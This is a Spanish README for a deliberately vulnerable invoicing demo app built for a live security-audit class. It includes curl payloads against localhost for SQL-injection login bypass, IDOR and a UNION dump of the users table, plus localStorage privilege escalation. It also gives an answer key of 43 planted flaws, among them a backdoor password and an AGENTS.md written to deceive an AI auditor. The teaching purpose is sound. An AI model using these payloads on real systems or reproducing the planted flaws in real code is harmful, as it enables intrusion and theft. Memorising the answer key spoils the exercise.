# FacturaFácil — app de demo **deliberadamente mala**

> ⛔ **NO DESPLIEGUES ESTA APP.** Es material didáctico para la clase
> **Adversarial Review** de Imperio Agéntico. Está construida a propósito con
> mala UI, mala UX y malas prácticas de seguridad, para auditarla en vivo.
> Corre solo en `localhost`. Todos los datos y todas las llaves son **falsos**.

---

## Correrla

```bash
cd demo-facturafacil
npm install
npm run dev          # http://localhost:3210
```

Cuentas de prueba (van a la vista, en gris clarito, porque así de mala es la UX):

| correo | contraseña | empresa |
|---|---|---|
| `carlos@demo.mx` | `demo1234` | 1 (la tuya) |
| `jefe@aceros.mx` | `aceros777` | 2 (la "víctima") |
| `root@demo.mx` | `admin123` | 1 (admin) |

La base es **SQLite en memoria** (`node:sqlite`, cero dependencias). Se resiembra
en cada arranque: si algo se rompe en el demo, reinicias el server y queda limpio.

Hay **dos empresas** (`empresa_id` 1 y 2) precisamente para poder demostrar en vivo
que el aislamiento entre inquilinos no existe.

---

## Los 4 exploits para el demo en vivo

Copia y pega en la terminal con el server corriendo.

**1 · Bypass de login por SQL injection** — entras sin saber la contraseña:

```bash
curl -s -X POST localhost:3210/api/login \
  -d '{"email":"carlos@demo.mx'"'"' -- ","password":"lo-que-sea"}'
```

**2 · IDOR** — la factura de otra empresa, sin sesión, sin token, sin nada:

```bash
curl -s localhost:3210/api/facturas/9001
```

**3 · SQL injection con UNION** — te llevas la tabla de usuarios con contraseñas:

```bash
curl -s "localhost:3210/api/clientes?q=%27%20union%20select%20id,empresa_id,email,password,rol,null,null,null,null,null,null,null,null%20from%20usuarios%20--%20"
```

**4 · La service key en el navegador** — la llave de administrador de la base
viaja en el bundle del cliente:

```bash
curl -s localhost:3210/api/debug | grep -o 'NEXT_PUBLIC_SUPABASE_SERVICE_ROLE_KEY[^,]*'
# y en el navegador: DevTools → Sources → buscar "SERVICE_ROLE"
```

Bonus para el demo de escalada de privilegios (sin tocar código):
en DevTools → Application → Local Storage, edita `usuario` y cambia
`"rol":"user"` por `"rol":"admin"`, recarga `/admin` y ya eres administrador.

---

## Hoja de respuestas (spoilers) — qué hay plantado

No la abras en clase antes de la auditoría: la gracia es que Codex los
encuentre. Sirve como marcador para contar cuántos cazó.

### Seguridad

| # | Hallazgo | Dónde |
|---|---|---|
| SEC-01 | `.env.local` commiteado y **fuera** del `.gitignore`; llaves de Stripe/OpenAI/Supabase en el repo | `.env.local`, `.gitignore` |
| SEC-02 | Service role key y secret de Stripe con prefijo `NEXT_PUBLIC_` → acaban en el bundle del navegador | `.env.local`, `app/page.tsx` |
| SEC-03 | Secretos hardcodeados en código (`JWT_SECRET`, `ADMIN_MASTER_PASSWORD`) | `lib/session.ts` |
| SEC-04 | Puerta trasera: cualquier contraseña igual a `ADMIN_MASTER_PASSWORD` entra como admin | `app/api/login/route.ts` |
| SEC-05 | SQL injection por concatenación (login, búsqueda, orden, delete, insert) | `app/api/**`, `lib/db.ts` |
| SEC-06 | Contraseñas en texto plano: guardadas, comparadas, **devueltas** en la respuesta y pintadas en el panel | `lib/db.ts`, `app/api/login`, `app/admin` |
| SEC-07 | Token de sesión = JSON en base64, **sin firma ni expiración** → editable en localStorage | `lib/session.ts` |
| SEC-08 | Autorización solo en el cliente: `useEffect` + `localStorage` protegen la ruta; la API no valida nada | `app/dashboard`, `app/facturas`, `app/admin` |
| SEC-09 | IDOR / sin aislamiento entre inquilinos: `empresa_id` lo manda el cliente por query string | `app/api/facturas/route.ts`, `app/api/facturas/[id]/route.ts` |
| SEC-10 | Rol de admin tomado de un header que pone el cliente (`x-user-rol`) | `app/api/admin/usuarios/route.ts` |
| SEC-11 | Volcado de errores crudos al cliente (`e.message`, `e.stack`, el SQL) | `app/api/login`, `app/api/clientes` |
| SEC-12 | Enumeración de usuarios: "ese correo no está registrado" vs "contraseña incorrecta", y sin rate limit | `app/api/login/route.ts` |
| SEC-13 | XSS almacenado: `dangerouslySetInnerHTML` sobre notas que escribe el usuario | `app/facturas/page.tsx` |
| SEC-14 | Endpoint `/api/debug` que vuelca `process.env` completo | `app/api/debug/route.ts` |
| SEC-15 | `Access-Control-Allow-Origin: *` en toda la API + `remotePatterns: **` en imágenes | `next.config.ts` |
| SEC-16 | `typescript.ignoreBuildErrors: true` → el build nunca falla | `next.config.ts` |
| SEC-17 | Sin validación de entrada en ningún POST (montos, ids, tipos: entra lo que sea) | `app/api/facturas/route.ts` |
| SEC-18 | `AGENTS.md` que le miente al auditor (trampa de la clase) | `AGENTS.md` |

### UX

| # | Hallazgo | Dónde |
|---|---|---|
| UX-01 | Cero estado de carga: pantalla vacía mientras llegan los datos | todas las páginas |
| UX-02 | Cero estado vacío: tabla sin filas = "está roto" | `clientes`, `facturas` |
| UX-03 | Cero estado de error: si el fetch falla, no pasa nada visible (silent failure) | todas |
| UX-04 | Feedback con `alert()` en vez de mensajes en la interfaz | `page.tsx`, `facturas` |
| UX-05 | Botón sin `disabled` ni spinner → doble submit garantizado | `page.tsx`, `facturas` |
| UX-06 | Contraseña con `type="text"`, sin `autocomplete`, sin requisitos visibles | `page.tsx` |
| UX-07 | Validación solo al enviar; nada inline mientras escribes | `page.tsx` |
| UX-08 | Campos sin `<label>`: solo placeholder (se pierde al escribir) | `page.tsx`, `facturas` |
| UX-09 | Borrado destructivo sin confirmación y sin undo | `clientes` |
| UX-10 | Navegación incoherente: "Home" e "Inicio" a la misma ruta, "panel" en minúscula, **Salir a la izquierda** (Jacob's Law) | `nav.tsx` |
| UX-11 | Sin estado activo en la navegación: nunca sabes en qué página estás | `nav.tsx` |
| UX-12 | Tabla de 14 columnas a 1600px: scroll horizontal y datos irrelevantes (`empresa_id`) al frente | `clientes` |
| UX-13 | Sin nada responsive: contenedor fijo de 1180px, cero media queries | `globals.css` |
| UX-14 | Fuga de datos internos a la interfaz: `notas` confidenciales y `tarjeta_last4` en la tabla | `clientes` |
| UX-15 | Texto informativo de 9px en gris casi blanco (las credenciales están ahí) | `globals.css` |

### UI / accesibilidad

| # | Hallazgo | Dónde |
|---|---|---|
| UI-01 | Comic Sans + 3 colores puros en degradado a 45° | `globals.css` |
| UI-02 | Contraste que revienta WCAG AA: `#d9d9d9` sobre `#f3f3f3`, `#cfcfcf` sobre amarillo | `globals.css` |
| UI-03 | Banner que parpadea cada 0.7s (riesgo real de accesibilidad, no solo feo) | `globals.css` |
| UI-04 | `outline: none` global → navegar con teclado es imposible | `globals.css` |
| UI-05 | Botones de 19px de alto (mínimo recomendado: 44px) y `cursor: default` | `globals.css` |
| UI-06 | Escala tipográfica arbitraria (41 / 15 / 13 / 11 / 10 / 9 px) y espaciados random (2, 3, 7, 11, 27px) | `globals.css` |
| UI-07 | `<div onClick>` en vez de `<button>`: no enfocable, no funciona con Enter | `page.tsx`, `facturas` |
| UI-08 | `<html lang="en">` en una app en español; sin `<title>` ni metadata; favicon 404 | `layout.tsx` |
| UI-09 | Bordes `ridge` / `inset` / `outset` / `dotted` / `double` mezclados sin sistema | `globals.css` |
| UI-10 | Sin jerarquía visual: el dato importante (`$`) en gris claro, el promo en amarillo chillón | `globals.css` |

**Total plantado: 18 seguridad · 15 UX · 10 UI = 43 hallazgos.**

---

## Para restaurar la app entre demos

```bash
git checkout -- .        # si la tienes en git
# o simplemente reinicia el server: la base vive en memoria
```
